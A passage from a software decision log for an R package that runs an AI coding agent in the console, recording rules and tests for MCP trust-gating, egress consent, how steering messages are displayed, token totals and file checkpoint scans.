  `.mcp.json`, `.codex/config.toml`, `.cursor/mcp.json`, `.vscode/mcp.json` and `.pi/mcp.json`, are
  trust-gated paths (`trust_gated_paths()`, so `trust_resources_present()` too): a pulled change
  asks again, and a project holding only `.mcp.json` asks the trust question.
- Rule (gptr's own MCP writes, F-82): `gptr_mcp_add()` and `gptr_mcp_remove()` at project scope take
  `trust_holds()` before the locked write of `.gptr/mcp.json` and `trust_carry()` with the sha256 of
  the bytes written, as `settings_write()` does, so the project stays trusted. P18 (`mcp-config.R`,
  L4) calls these two P08 (L6) functions, two contract edges of the layering test
  (`arch_contract_edges()`).
- Rule (merging foreign servers, F-109, F-110, F-111): foreign servers merge by transport, command,
  args, url, env, headers and cwd, fields of zero length ignored, so an empty `env` or `headers`
  object is the same server as none; their tool-list cache key adds env and cwd (stdio) or headers
  (HTTP) only when present, so keys of servers without them are unchanged. A colliding name becomes
  `<harness>_<name>`, then `_2`, `_3` until unique, and no entry is lost. In an untrusted project
  every project source ranks after every user source, and gptr's own-file shadowing applies only
  between gptr's two files.
- Contract-visible: 04 sections 7.18 (`mcp_config_all()`), 10.1 (ranks), 11.9 (the MCP cache keys),
  12.2 (`helper-arch.R`) and 15.2 IC-52; `?gptr_trust`, `?gptr_config`, `?gptr_reload`; NEWS.
- Tests: test-ext-plugins.R "a user skill wins over a settings plugin's skill of the same name
  (F-113)", "a relative plugins entry is found from the project root (F-118)"; test-ext-load.R
  "gptr_reload() retries an extension file that failed to load (F-114)"; test-mcp-config.R "the MCP
  files of other harnesses in a project are trust-gated (F-83)", "gptr's own project mcp.json writes
  keep the project trusted (F-82)", "foreign servers that differ only in env, headers or cwd stay
  apart (F-109)", "an empty env or headers object is the same server as none (F-109)", "colliding
  foreign names are made unique; no entry is lost (F-110)", "an untrusted project's servers never
  take a user server's name (F-111)". Evidence: progress/fixes.md FIX-44.

## D-300 - FIX-48 Decisions of the comprehensive review taken without a code change (2026-10-29)
- Rule (classifier costs, DEC-10; ledger L-62, L-63): the documented variable changes the classifier
  does not read and the accepted false refusals and questions stay as they are.
- Rule (console output, DEC-15; ledger R6-SS-6): output the console does not indent is not filtered
  for secrets; only a tee that shows output at flush points could, which ends live output.
- Rule (documents, DEC-19, DEC-20, DEC-22; F-43, F-46; ledger L-60): blocks stay independent:
  regenerating a stale turn leaves later turns' blocks as they are, and a later turn that depends on
  it is re-asked with `replay = "live"` on that call (the review proposed `"record"`, under which a
  fresh block replays; `36badf5c`). Only blank lines may separate a call's statement from its
  blocks; skipping comment lines would conflict with the `#~` undone statements and
  `gptr_export()`'s run count. `gptr_source(model =)` stays, and applies to every `peter()` or
  harness call the file asks again; `gptr_coach()`, team and fan-out calls keep their models.
- Rule (provider timing and routes, DEC-41, DEC-43; F-132, F-165): the idle timeout stays 90 s;
  `?gptr_options` and the language-models guide suggest `options(gptr.idle_timeout = 300)` for
  high-effort reasoning on OpenAI or Google, and one live request at the highest effort is a release
  step. System 1 classifier calls inside a coaching child are allowed and not gated by the model
  gate: they send only the judged values and keep the egress check; 08 section 3.3 says every chat
  model request is gated.
- Rule (costs, DEC-49; F-121): on claude-cli models the dollar figures stay the CLI's API-equivalent
  estimate, not a charge, and cost limits use them, as `?gptr_usage` says.
- Rule (security texts, DEC-51, DEC-52, DEC-63; F-88; ledger records-7): `gptr_step()`,
  `gptr_wait()` and `gptr_export()` get no row in `risk-functions.csv`: an unlisted function reads
  level 1, and `gptr_export()` from model code is refused at run time (`doc_control_guard()`).
  `gptr_models(refresh = TRUE)` and `gptr_providers(check =, check_login =)` stay level 0 in plan
  mode (no key is sent; only gptr's cache is written), and `?gptr_security` says plan mode's
  read-only does not mean no network or process. The worker reads its child's result with
  `readRDS()` (R/subagent-worker.R:537; the CVE-2024-27322 pattern before R 4.4, and the exported
  objects are R objects by design); `?gptr_security` says so, and a two-line R 4.4 guard is added
  only if model code in a worker is shown to overwrite the result path under auto.
- Rule (browser close, DEC-35; ledger FIX-35 F2 and F3): F3's retry stays, since it lets a pending
  lease recover, and F2 is closed: the close fails closed at its 10 s deadline, and open and close
  took 0.55 s and 0.40 s at loads of 30 to 60.
- Rule (processx floor, DEC-36; ledger L-58): the floor stays 3.8.0 and a job's end time stays an
  upper bound; raising it for `get_end_time()` would narrow the install base before the first
  submission for a sub-second gain.
- Rule (release, DEC-59, DEC-60, DEC-61, DEC-62): #93 merges first, then the pkgdown deploy (the
  README links `articles/tailor-and-coach.html`), then the incoming check with remote URLs,
  win-builder and R-hub on the final tarball, then the submission; no README workaround. No P29 test
  file joins the CRAN test list, whose 35 files reach all but 12 R files. `cran-comments.md`'s
  numbers are a submission-day checklist, with no test pinning them. The six pages of session S3
  methods get no examples (registered methods, not exports).
- Rule (records, DEC-64, DEC-65): FIX-27..FIX-36 and the long D-262, D-267 and D-272 entries are not
  condensed (dev/ is outside the package, and the ledger cites them by line). P29h, the live
  calibration of coached against starting harnesses (08 Part 4), is not part of 1.0: deferred, with
  D-275's wording kept.
- Contract-visible: `?gptr_doc`, `?gptr_source`, `?gptr_options`, `?gptr_usage`, `?gptr_security`;
  08 sections 3.3 and 3.5 (limit 8) and Part 4; `cran-comments.md`; dev/HANDOFF.md's Remaining.
- Tests: none (no code change). Evidence: progress/fixes.md FIX-40, FIX-43, FIX-44, FIX-45 and
  FIX-48; progress/open-findings.md.

## D-301 - P30 A sent message is written at once as its receipt, never again at delivery (2026-11-02)
- Rule (P30 T1; the maintainer's report on 1.0.1: "when users steer, the steering text does not stay
  in the session: after Enter it just goes away; it is hard to tell the user's steering text from the
  agent's output; when the terminal flushes, the steering text does not stay"): a message the person
  sends while a run goes, from the composer (Enter, Tab), a D console's line, a line a question read
  past, the pause menu's `s` and `f` or a chat prompt into a session running in the background, is
  written at once by `console_receipt()` as the person's rows at column 0 on the input band:
  `steer> <text>` (the agent reads it at its next step boundary) or `next> <text>` (after this
  answer; also any text starting with `/` or `!`), the word mirroring the prompt `peter> `, the same
  in ASCII and without colour, the text escaped, whole and wrapped under itself (a word wider than a
  row, as unspaced CJK text is, breaks at its width; review: the terminal wrapped it to column 0, off
  the band). A steer on a CLI route ends with a dim `(after the CLI's answer)`, on its own row under
  the text where the last row is full, also under the pause menu's `steer> ` line (D-303; review: it
  was dropped there). It goes between whole rows, also inside a streaming paragraph, as a block of its own; the
  live row is cleared and drawn again under it. Supersedes D-242's dim queue line
  (`↳ steer · <text>`, cut to one row, not printed while a T console's live row showed the queue) and
  delivery row (`› <text>` at the step boundary, the glyph, column and band of an answer's echo), and
  D-245's hold of a queue line until the answer's block ended (`rec$queued`), which kept a sent steer
  off the transcript for the paragraph; `the$echoed` goes with it (a line a question read past now
  gets its full receipt instead of `↳ steer · not an answer`).
- Rule (delivery): `console_on_queue_update()` writes nothing for the console's own sources (`repl`,
  `pause_menu`), which always showed a receipt; a `pipe` or `api_user` item (a pipe into the running
  session from code, `gptr_steer()`) is written when the loop takes it, in the receipt's words. A
  chat prompt into a session running in the background is queued with source `repl`
  (`route_continue()` reads the console turn's attribute `gptr_console`), so it shows its receipt
  when sent and nothing when the loop takes it (review: as a `pipe` item it was written again once
  the session was waited on in the foreground); `s |> peter()` in code stays a `pipe`. The relay to
  the model is the same for every user source (IC-55). A follow-up held for the next prompt is echoed
  as that prompt, `peter> <text>`, as before. Up's take-back (`console_taken_back()`) writes a dim
  `↳ steer taken back · <text>` (`follow-up`), cut to one row, as a block of the person's lines
  (`console_person_write()`, which receipts use too); the text is in the draft again (review: it was
  written straight into the stream, so it sat glued between two rows of a streaming paragraph, and it
  named no text).
- Rule (follow-up, the maintainer's spacing request): a receipt or a take-back written while text
  streams stands as its own block, one blank row on each side, by the console's block gaps
  (console_gap()); between two paragraphs the renderer's held blank row and the gap were both
  written (two blank rows under the receipt), so the renderer now drops its held blank row where
  its row's block gap was written (`before_output()` says so). The answer to a steer, the next
  answer with no tool call between, opens a block of its own: it continued the answer before it
  with no blank row, so the reply to the steer read as the same paragraph (the end of an answer
  lets the next one's text open a block, as #41 did for a message's text blocks).
- Rule (amendment, P30's live steering test of PR #108): a receipt shows a tab as a blank, as the
  live row does (a pasted tab reached the terminal raw and moved to its next tab stop); the text
  sent keeps it. Up's take-back wraps under its text as a receipt does (`console_person_rows()`),
  no longer cut to one row (at 80 columns it was cut with an ellipsis under a receipt that
  wrapped). `?peter` says a CLI steer's note shows once the run has sent its request, and a steer
  sent before the first request goes with it. Not changed: a D console's row before the run says
  `ctrl-c stop`, then `ctrl-c pause` once the run starts (D-309), as no pause menu is offered
  before the run there and a Ctrl-C then stops the call (captures `steer-fix3/e1-dumb-prerun-row`,
  `e2-dumb-prerun-ctrlc`). Test: test-console-render.R "a receipt shows a tab as a blank; a
  take-back wraps as a receipt does (P30)".
- Precedent: Codex 0.157.1 keeps a queued message's preview in its bottom pane and turns it into a
  user cell at delivery (P28 evidence). gptr has one live row, gone while an in-process `r` call runs
  and lost when the terminal scrolls, so the receipt goes to the scrollback when sent.
- Not changed: the steer relay and the queue items (IC-55); documents record what was delivered.
- Contract-visible: 04 section 15.10 (Queued and delivered messages, A follow-up is the next prompt,
  Whole rows), the `builtin_console` row of section 7.14, IC-55 (`repl`), IC-76's note; 03 sections
  on the interrupt policy and typing during a call; `?peter`; the interactive-console vignette; NEWS
  1.0.1.
- Tests: test-console-render.R "a message with a receipt is not shown again when the loop takes it
  (P30, D-301)", "a receipt is the person's rows: wrapped under the text, a CLI steer says so
  (D-301)"; test-console-typing.R "a sent steer's receipt shows at once, before the next text, never
  again (P30, D-301)", "a line sent while an answer streams shows at once, between whole rows
  (D-301)", "a steer taken back says so, naming it, a block of its own (Task 37, D-301)", "a steer
  taken back as text streams is a block of its own, naming it (P30 review)", "a terminal: the draft
  shows on the live row as text streams; Enter steers (D-243)"; test-console-repl.R "a chat prompt
  that steers a running session is the console's own item (P30 review)"; the CJK case of "a receipt is
  the person's rows"; test-console-typing.R "a receipt between two paragraphs has one blank row on
  each side (P30 follow-up)", "the answer to a steer is a block of its own, after the one before (P30
  follow-up)".

## D-302 - P30 The live row counts what is queued (2026-11-02)
- Rule (P30 T2): the live row's queue term is a count, its kind named where one message waits:
  `1 steer queued`, `1 follow-up queued`, `2 queued` (`console_queued()` returns the kinds). With an
  empty draft the hint is `↑ edit` alone where Up takes a message back; the queued text is no longer
  on the row (`↳ steer · <text> · ↑ edit`), as its receipt holds it, so the collapse rule loses the
  step that cut the queued message. The kind also tells the person's queue from a sub-agent group's
  (`sub-agents 0/3 · 2 active · 1 queued 5s · 1 steer queued`).
- Contract-visible: IC-82 live row text and collapse rule.
- Tests: test-console-input.R "the live row says what the run does, its queue and the person's draft
  (D-243)" and the sub-agent and frozen-row tests; test-console-typing.R "a terminal: Tab queues a
  follow-up, a second run; Up takes back, Ctrl-U discards".

## D-303 - P30 Answers are read under their question (2026-11-02)
- Rule (P30 T3): every read that answers a question (approval, choice, text, secret, the pause menu's
  key) reads at `ui_answer_prompt()`, `  › ` (ASCII `  >> `), two columns in under the question's
  `? `; echoes of a drained answer use it too. Column 0 on the band holds only the person's messages
  to the agent: `peter> `, `steer> `, `next> `. The pause menu's `s` and `f` read their text at
  `steer> ` and `next> ` (`console_ask(accept, prompt)`), so the line read is the receipt
  (`policy_enqueue(shown = )`); their `? Steer` and `? Follow-up` titles and the second
  `draft kept` row go. A secret's read shows nothing typed and writes no row about it. The rule that
  a typed draft is never an answer, and its `draft kept, back after your answer` row, stay.
- Rule (review): the pause menu's `[s]` line read at `steer> ` is the receipt; what it does not say
  follows on a dim row of its own (`console_receipt(shown = )`): `(after the CLI's answer)` on a CLI
  route, `(runs after this answer)` for `/` and `!` text, the next prompt in a chat (it was a second
  receipt, `next> !ls`, under `steer> !ls`). An empty line there sends nothing and leaves its bare
  `steer>` row, as an empty prompt leaves `peter>`; erasing a written row is not possible in RStudio,
  R.app or Positron, so that row stays (accepted).
- Rule (review, TERM=dumb): macOS libedit in a D console drew the typed answer over `  › ` (the row
  read `y ›`) when the quiet prompt's hidden `\r\033[K` came first and a blank and a wide glyph
  followed; `gptr_readline()` now writes the prompt's leading blanks first, then the hidden
  `\r\033[K\033[<n>C`, which erases a key echoed in that moment and steps back over them, so every
  readline counts the same width. A T console's banded prompt starts hidden and is unchanged; an
  unbanded one writes other bytes for the same screen, which the pty helper `pending()` reads.
- Rule (the lost Enter of the steering repro, manual mode: an Enter pressed 2 s after answering `y`,
  while the approved `r` call ran, left the draft unsent): not reproduced on these sources, in tmux at
  80 and 100 columns with the Enter 0.2, 0.6, 2 and 4 s after the answer, nor with the installed
  integration build; each time the steer was queued when the call returned and delivered at the next
  boundary. Its receipt now shows the moment it is queued, so a lost Enter would be visible.
- Contract-visible: 04 section 15.10 (the pause menu, every console question, the band); `?peter`.
- Tests: test-console-interrupt.R "the pause menu is a console question: its keys under it, read at
  the chevron (D-243)", "a block pasted at the pause menu's steer question is one steer (review round
  1)", "on a CLI route the pause menu's steer says it waits for the CLI's answer (P30 review)", "!code
  read at the pause menu's `steer> ` says it runs after the answer (P30 review)"; test-console-typing.R
  "TERM=dumb: the answer shows after its prompt under the question (P30 review)"; test-console-ui.R,
  test-console-repl.R prompt expectations; the pty helpers `pty_asked()` and `term_rows()` (`\b`,
  `\033[<n>C`).

## D-304 - P30 Consoles without a composer say how to steer (2026-11-02)
- Rule (P30 T4): where the console holds what is typed while peter works and the pause menu is
  offered (`console_typed_fate()`: Positron, RStudio, R.app and, review, Windows' Rterm, which has no
  composer either), the banner and `/help` say what becomes of typed text (Positron: `text typed
  while peter works waits as R code`; the others: `lines typed while peter works run after its
  answer`) and that the key, then `s`, steers; the live row says `<key>, then s, to steer` there too,
  adding `typed lines run after this answer` outside Positron (RStudio's read `esc pause · typed
  lines run next`, and the person's typed line vanished until it ran as the next prompt). R.app draws
  no live row (P28). Windows was not run; its classes and keys come from the code (console_class()
  "L", Ctrl-C).
- Contract-visible: IC-82 live row text; `?peter`; the vignette.
- Tests: test-console-input.R "Positron's and RStudio's rows say the key, then s, steers there
  (steering review)"; test-console-wait.R "an IDE console's row says what its key does and where
  typed lines go" (Windows' Rterm too); test-console-repl.R "in Positron, RStudio and Windows the
  banner says how to steer (D-304)"; test-console-commands.R `/help` per console.

## D-305 - P30 No live row around a question (2026-11-02)
- Rule (P30 T5; seen live in RStudio with claude-cli: the row `▌ r · esc pause · typed lines run
  next` was drawn between an egress consent question and its prompt, and two copies stayed in the
  transcript, where RStudio cannot erase a row once a line ends after it): `gptr_readline()`, every
  read of the console, clears a live row that shows before anything else, so a question it writes
  itself (a long `gptr_confirm()` question) is not followed by a redrawn row, and readline's prompt
  never follows one; `console_before_message(kind = "prompt")` clears it also when no foreground
  record is found (a nested call's question). Launch boundaries without a foreground record still
  leave it (no display bytes from a nested or background launch), except where a sub-agent's
  record owns the row (a direct team's or fan-out's, whose children are no foreground record):
  there a launch clears it too (follow-up, #99 review: a child's process wrote after the row). The
  row is drawn again after the answer, by `console_asked()` in a T console or the row's task once
  the run waits.
- Contract-visible: IC-82 (Every console write).
- Tests: test-console-input.R "a question clears the live row first; none is drawn before its
  answer (P30, D-305)", "a launch clears a sub-agent group's row, which no foreground record owns
  (#99 review)".

## D-306 - P30 follow-up: gptr_confirm() asks the console's question; typed text is never mixed in (2026-11-02)
- Rule (the 1.0.1 review's console findings, lane H; seen live with Azure: keys typed after a prompt
  was sent became the egress question's pre-filled answer, `  > draft words`, and Enter declined it;
  the question used `> ` and `[y/N]`, unlike every other question): the `ui.get` UI has an optional
  `confirm(question, default = FALSE)` (contract section 10.2 row 22); gptr_confirm() asks it where
  the UI has one, else `<question> [y/N] ` at readline as before. The console's
  (ui_console_confirm()) is a console question: `? <question>`, its keys row `y yes · n no · enter
  no` (Enter's word the default's), read at `  › ` by ui_console_read(), a console command typed
  there waiting for the next prompt; it is the egress, trust, `.Rbuildignore`, transcript and
  secret-prompt questions' look in every console the console UI serves, plain R and Jupyter too.
- Rule (typed before the run): a question before the run is on record (the egress question comes
  from gateway_guards(), before agent_start, with no policy target) drains fd 0 in tty_drain_mode()
  too, as the question itself reads in the saved modes where a partial line waits: a T console's
  keys become the composer's draft (line ends and Tab as blanks, cursor keys and Ctrl-C dropped, as
  no run takes a message yet), shown by the `draft kept` row and on the live row after the answer;
  a D console's lines go to the history (console_keep()). Never the answer.
- Rule (typed during peter()'s start): keys typed after Enter on `peter(...)` were echoed by the
  terminal until the background probe turned the echo off, and the banner was drawn after them
  (`Make these ... done  gptr 1.0.1 · claude-`). The probe also asks for the cursor's position
  (`ESC [ 6 n`; tty_unreply() drops its report); tty_echo_erase() leaves and clears the rows the
  echoed text took from column 1, where its last row's width fits the reported column, else the
  cursor's row alone. The text stays the prompt's draft, as before.
- Not changed (deferred): a line typed within about 0.1 s of sending a prompt, somewhat later on
  a loaded machine, is still echoed raw once by the terminal, between readline's return (which
  restores the echo) and the call's no-echo modes (two `stty` runs). In tmux runs a line sent 0.1 s
  after the prompt was echoed in 6 of 11 (idle and under load), one sent 0.15 to 0.3 s after it in
  none of 20 (follow-up review: the first record said some 60 ms, too narrow). Since D-301 it is
  two rows (the raw echo and its receipt), no longer three; narrowing the window means caching the
  prompt's modes across calls, which a `!system("stty ...")` could make stale.
- Rule (amendment, typed while an in-process call runs; live steering test of PR #108: `AAA`
  Enter, `BBB` Enter, `CCC` Up ` tail` Enter typed during a 20 s `r` call went as one three-line
  steer under one receipt, and an Up after an Enter never took its message back): what piles up
  while an in-process tool holds the reactor arrives as one batch, off the polling beat. Without
  bracketed-paste markers, outside a paste, in a call that turned bracketed paste on (where a paste
  comes marked), `console_keys()` now cuts it after each Enter, Up and Tab and composes the pieces
  in turn, acting on each before the next: each Enter sends its own message with its receipt, a Tab
  sends the text before it as the other kind, and an Up takes back what an Enter before it sent.
  Marked batches, batches on the beat (`paste`) and calls without the mode keep IC-76's paste rule.
  Accepted: a multi-line paste off the beat in a terminal that ignores the mode is one message per
  line. Follow-up (verification of the amendment: `one risk` Enter, Up, ` of overfitting` Enter,
  `then plot` Tab, then a marked paste, all in one blocked window, went as one two-line steer and a
  draft `then plot<Tab>` before the paste): a marked batch off the beat is cut the same way up to
  its paste's start marker; the paste and what follows it stay one piece, as pasted text may hold
  an end marker (D-263), and a batch whose first marker is an end marker is not cut.
- Contract-visible: section 10.2 row 22 (`confirm`), the `gptr_confirm()` row, `gptr_init(path)`,
  IC-76's drain passage and its batch off the beat, the `tty_query()` and `tty_unreply()` rows and
  section 15.10's background probe (the cursor query); `?gptr_init`.
- Tests: test-console-ui.R "gptr_confirm() asks as a console question: keys under it, the chevron
  (D-306)", "what was typed before a run starts is never a question's answer (D-306)";
  test-console-repl.R "keys the terminal echoed before the probe are erased before the banner
  (follow-up)"; test-console-typing.R "keys piled up off the beat are typed: each Enter, Up and Tab
  acts in turn (D-306)"; tmux captures `before-egress-y`, `after-egress-y`, `dumb-egress`,
  `before-startup`, `after-startup`, `after-startup-wrap`, `steer-fix3/` (the amendment).

## D-307 - P30 follow-up: the person's no to a send is a notice, not an error (2026-11-02)
- Rule (lane H, seen live: `> n` gave `Error: gptr has not been told that it may send session
  context to azure at ...` and a `gptr_config(egress = utils::modifyList(...))` command, text
  written for a session nobody can ask): after the person declines the egress question,
  egress_check() signals `gptr_error_egress` with `declined = TRUE` and `Not sent: sending session
  context to <provider> at <origin> was declined.` / `Answer y when asked again to allow it, or
  choose another model.`, words that fit whatever asked, a prompt or a model listing, which sends
  no prompt (follow-up review: it said `Send the prompt again`, which claude/v1.0.1's listing
  question, `context = "listing"`, would contradict); `provider` and `how_to_ack` stay. The
  secret-prompt decline (`Not sent: the prompt contains a secret-looking value.`) carries
  `declined = TRUE` too. The console prints a declined error as a dim notice (repl_error());
  elsewhere it is an R error, as a call that sent nothing.
- Contract-visible: 04 section 3's `egress` condition row (`declined`).
- Tests: test-gptr-config.R "an interactive no says nothing was sent and how to go on (D-307)";
  test-gptr-gateway.R `gptr.prompt_secrets = "ask" asks first; a no sends nothing`.

## D-308 - P30 follow-up: token totals count the requests of unknown tokens (2026-11-02)
- Rule (lane H, seen live: one aborted request made a 16-turn session's footer read `unknown
  tokens`): token totals follow D-206's rule for cost. format_tokens() takes one total per request:
  the known sum, `+ 1 request of unknown tokens` for those that reported none, `unknown tokens` only
  when none did; the session footer (`print(session)`) and format_usage() (gptr_usage()'s footer,
  `/cost`) use it (`13.9k tokens in + 1 request of unknown tokens`). Supersedes D-021 item 2's
  display only: the usage data and their totals keep NA (IC-74).
- Contract-visible: `?gptr_usage`.
- Tests: test-session-budget.R "token totals count the requests of unknown tokens beside the known
  sum (D-308)" and the gptr_usage() footer expectation; test-session-object.R "unknown usage prints
  as unknown, never as zero (IC-74)".

## D-309 - P30 follow-up: what the live row and a call's header say (2026-11-02)
- Rule (live row words): every agent's text delta sets the row's word to `responding` (the main
  agent's row said `thinking 25s` through its whole streamed answer); a scheduled group counts the
  members not started as `pending`, only when there are some, its roster's label too (`pending
  gamma`, the labels aligned), so `queued` on the row is the person's messages alone (IC-82, D-302;
  #99 review: `1 queued 3s · 1 queued`). NEWS keeps its `queued counts` wording (not edited here).
- Rule (live row clock and start): a direct group's row counts from the group's start
  (`group$t0`, subagent_schedule()), as the row passes between its children (it went back from 1.2 s
  to 0.9 s); a console prompt's row shows from its Enter at verbosity 2+ (#98 review: nothing on
  screen for 10 s with codex, then `thinking 0s`). Before the run starts, through the checks before
  it (gateway_guards()'s model preparation, where a CLI's model listing runs, and its questions,
  which clear it), it is the row of the prompt's own record (`sent`, console_send()): `thinking
  <secs>` and the keys of a T console's composer, which reads them once the run starts, with the
  draft a question before the run kept (D-306), elsewhere `<key> stop`, as no pause menu is offered
  before the run. At agent_start the run's record takes
  it over, its clock from the same Enter (`rs$started`), before its model is prepared
  (checkpoints). The CLI model listing stays where it is (the catalog area, PR #106); the row shows
  while it runs (follow-up review: the first version drew it only from agent_start, after the
  listing).
- Rule (a call's header): the call row shows a path inside the project relative to it, as the
  approval's own row and the result row do, and a path, command or other argument too wide is cut
  in its middle (console_cut_middle()), its start and its file name kept, in the call row and the
  approval's own row (the approval of an edit stood under `edit  /private/tmp/.../scratch…`); code
  is split on CRLF, CR and LF there and in the approval's rows (`<U+000D>` ended every row of code
  a model sent with CRLF).
- Contract-visible: 04 section 15.10's live row `<state>` and group counts; 03's sub-agent passage;
  the teams-and-background vignette.
- Tests: test-console-render.R "the live row says responding while any agent's text streams (P30
  follow-up)", "a call's path is project-relative, cut in its middle to keep its file name", "a
  call's code split on CRLF and CR shows no <U+000D> (P30 follow-up)"; test-console-ui.R "an
  approval's own path row keeps its file name, cut in its middle (P30 follow-up)", "an approval
  splits its code on CRLF and CR, no <U+000D> (P30 follow-up)"; test-console-input.R "the live row
  counts its group and shows active phases without hiding pending work", "the live row shows from
  the run's start, its clock from the prompt's Enter (#98)", "a prompt's live row shows from Enter,
  before its run starts; a refusal ends it (#98)"; tmux capture `prerun-row`.
## D-310 - P16 Automatic file scans run in the R session (2026-11-02)
- Rule (amends #98's record, progress/first-response-bounded-scans.md, "an owned R worker"): the
  bounded scan (`ckpt_scan_run()`) runs in the R session, not in a supervised `Rscript` worker. It
  keeps #98's limits and semantics: at most 2,000 inspected entries (`ckpt_entry_max`, also the
  tracker's retention bound) and 256 captures within the byte limits; known paths first (a
  readable parent proves one absent), then breadth first, source-like names first, with the
  prune rules; at most `gptr.checkpoint_scan_timeout` seconds (2), checked between entries and
  before each capture. An interrupt the person continues from (the pause menu's continue) ends the
  scan too (reason "interrupted"); one that aborts keeps unwinding (no exiting handler, G3) and
  leaves the tracker as it was. A scan keeps the records it completed.
  `gptr.checkpoint_scan_budget` compares the scan's own time.
- Why: every mutating call paid two R process launches (0.6-0.9 s each, more under load); the
  deadline included start-up, so a busy machine reported "coverage incomplete (time limit)" and
  lost file undo even in an empty project; killed workers left their R temp directories; the
  worker loaded the installed gptr, not the loaded namespace; and its per-entry record files kept
  the 2,000-entry limit out of reach. In the session a 2,000-entry scan takes about 0.5 s (path
  classes are computed per directory in one call) and a small project's a few milliseconds.
- Trade-off: a filesystem call that blocks (a hung network mount, a slow listing of one huge
  directory) cannot be cut short in the session, as in 1.0.0; the timeout bounds the work between
  such calls.
- Removed: `ckpt_scan_main()`, the worker's spec and record files, `ckpt_scan_cleanup()`,
  `ckpt_scan_reap()` and the pending-child guard, the `ckpt_scan` entry of `proc_rscript()`, and
  test-ckpt-scan-lifecycle.R (its byte-cap and startup-path cases moved to test-ckpt-scan.R).
- Contract-visible: 04 sections 3.1 (options row) and 7.16; 03 sections 3.2 (`ckpt-scan.R` row)
  and 6.16 Files; `?gptr_options`; `?gptr_rewind` (its option list gains the timeout); vignette
  teams-and-background (.Rmd.orig now holds the paragraph too).
- Tests: test-ckpt-scan.R "the time budget stops a scan between entries and keeps what it
  completed", "a zero budget scans nothing and invalid budgets are refused", "an interrupt the
  person continues from stops the scan and keeps its records", "scans never capture protected
  paths, startup files, links or FIFOs"; test-ckpt-files.R "a request that spends
  gptr.checkpoint_scan_budget says so once per root". Evidence:
  progress/fixes-1.0.1/lane-A.md.

## D-311 - P16 A sync's observations replace the tracker's (2026-11-02)
- Rule (review of #98): a sync, the scan that brings the tracker up to date without recording (at
  the first mutating call of a turn or call, and at a CLI child's start), replaces the tracker's
  observations (rows, content hashes, mode bits, proven absences) with its own. A path it did not
  reach has no pre-image and no proven absence from before it, so a later recording scan neither
  restores an edit nor recreates a deletion made outside gptr between turns, and does not undo a
  file the person recreated as "created". Recording scans keep the unvisited observations of the
  turn's sync, as before. The first sync is the baseline (`gptr.checkpoint_track_file_max`).
- Why: a bounded sync can stop before a known path; its old hash then served as the pre-image of
  the next recording scan that reached the path, and rewinding that turn reverted the person's
  own edit or deletion. 1.0.0's syncs were complete, so this was new in #98.
- Trade-off: after a partial sync, a change a turn makes to a path the sync missed has no
  automatic backup that turn (unpredicted writes only; predicted targets are backed up before the
  call).
- Contract-visible: 04 section 7.16; 03 section 6.16 Files.
- Tests: test-ckpt-partial.R "a partial sync gives no pre-image to an edit or deletion made outside
  gptr", "a file recreated outside gptr after a proven absence is not undone as created".
  Evidence: progress/fixes-1.0.1/lane-A.md.

## D-312 - P16 File coverage is partial only where a scan stopped early (2026-11-02)
- Rule (review of #98): a files fragment's coverage is `"partial"` only when a scan of its interval
  stopped early (time, entry limit, interrupt, an unreadable directory or an unavailable path). A
  complete scan that hit a capture limit, a size limit or an unreadable file keeps coverage
  complete; those files' later changes are rows without a pre-image, as in 1.0.0, and a
  same-size, same-time edit of a file without a backup goes unseen, as in 1.0.0 (the
  39b553a4 rule that made such scans partial is withdrawn).
- Rule: the files checkpointer skips R code whose classified effects are only reads and object
  writes (`ckpt_file_free()`: `gptr_risk()` categories within `read` and `object_write`; an
  unlisted function, a session change, a file write or code without a risk is file-capable); the
  objects checkpointer still records it. A per-turn scan at `agent_end` follows only a turn that
  synced the tracker, which a file-capable call does; CLI routes scan every turn (IC-65).
- Why: any project over 256 capturable files was capture-capped, and any over 2,000 entries
  partial, so every rewind there warned `gptr_warning_rewind_partial`, put a `<rewind>` block in
  the next request and made `/undo` ask "Undo anyway?", also for turns that only assigned objects
  or only answered in text. `?gptr_rewind` promises that a full restore tells the model nothing.
- Contract-visible: 04 section 7.16; 03 section 6.16 Files; `?gptr_rewind`.
- Tests: test-ckpt-scan-integration.R "R-only and text-only turns rewind fully in capped and
  partially scanned projects", "a complete scan with capped captures leaves undo coverage
  complete", "a real unreadable file is listed without a backup until it can be read";
  test-ckpt-partial.R "a complete scan that cannot back up a file keeps coverage and lists its
  edits"; test-ckpt-rewind.R "R code that can write no file skips only the files checkpointer".
  Evidence: progress/fixes-1.0.1/lane-A.md.

## D-313 - P16 Peter's own writes to unobserved or unbacked targets are undone on every route (2026-11-02)
- Rule (review of #98): a predicted target that no scan observed (outside the walk, or beyond a
  partial inventory: not in the tracker's rows or proven absences) gets its state just before the
  call as its explicit pre-image on every route, as API routes did. A target a scan observed gets
  one on every route while it still holds what that scan saw (`ckpt_as_scanned()`): its content
  hash, or, for a file the scan inventoried without a backup (past the capture limit or the
  baseline size), its size and modification time, or its proven absence; else the turn's
  recording scan, which holds the turn-start observation, records it. This withdraws #98's
  content-hash-only rule for CLI routes (`sync = FALSE`; its record,
  progress/first-response-bounded-scans.md, "Matching size and modification time alone do not
  prove ...") and restores 1.0.0's (D-201). So `/undo` reverts Peter's own approved edit of an
  unscanned or unbacked file and removes a file Peter created, and the report and the `<rewind>`
  block name both.
- Why: #98 marked such targets "?" on CLI routes and dropped their rows, so `/undo` on claude-cli
  and codex left Peter's own edit and new file in place, named neither, and reported only "file
  coverage"; the same prompt on an API route restored both. In a project of 257 to 2,000 entries
  a complete scan backs up 256 files, so most served edits there had no pre-image.
- Trade-off: a native CLI edit of an unscanned file earlier in the same turn is not undone (no
  scan saw the original), as for any unscanned file; the row restores the content from just
  before Peter's call. A native edit of a file without a backup that keeps its size and
  modification time becomes the pre-image, as an unpredicted write's does on API routes (D-312,
  as in 1.0.0); one that changes either is recorded by a recording scan without a pre-image.
- Contract-visible: 04 sections 7.16, IC-65 and IC-79 (section 15, which also stops claiming a
  full walk); 03 section 6.16 Files; D-201 edited in place.
- Tests: test-ckpt-partial.R "a CLI-served write to a target no scan observed is undone to its
  prior state", "a CLI-served write that creates an unobserved target is removed by undo", "a
  CLI-served write outside the project is undone to its state before the call", "a CLI-served
  write to a scanned file without a backup is undone while it is as seen"; test-ckpt-files.R "CLI
  calls back up an unhashed target only while its size and mtime match the scan";
  test-ckpt-scan-integration.R "real partial checkpoints preserve targeted writes and report
  native coverage honestly", "a CLI-served write to a real scanned file past the capture limit is
  undone". Evidence: progress/fixes-1.0.1/lane-A.md.

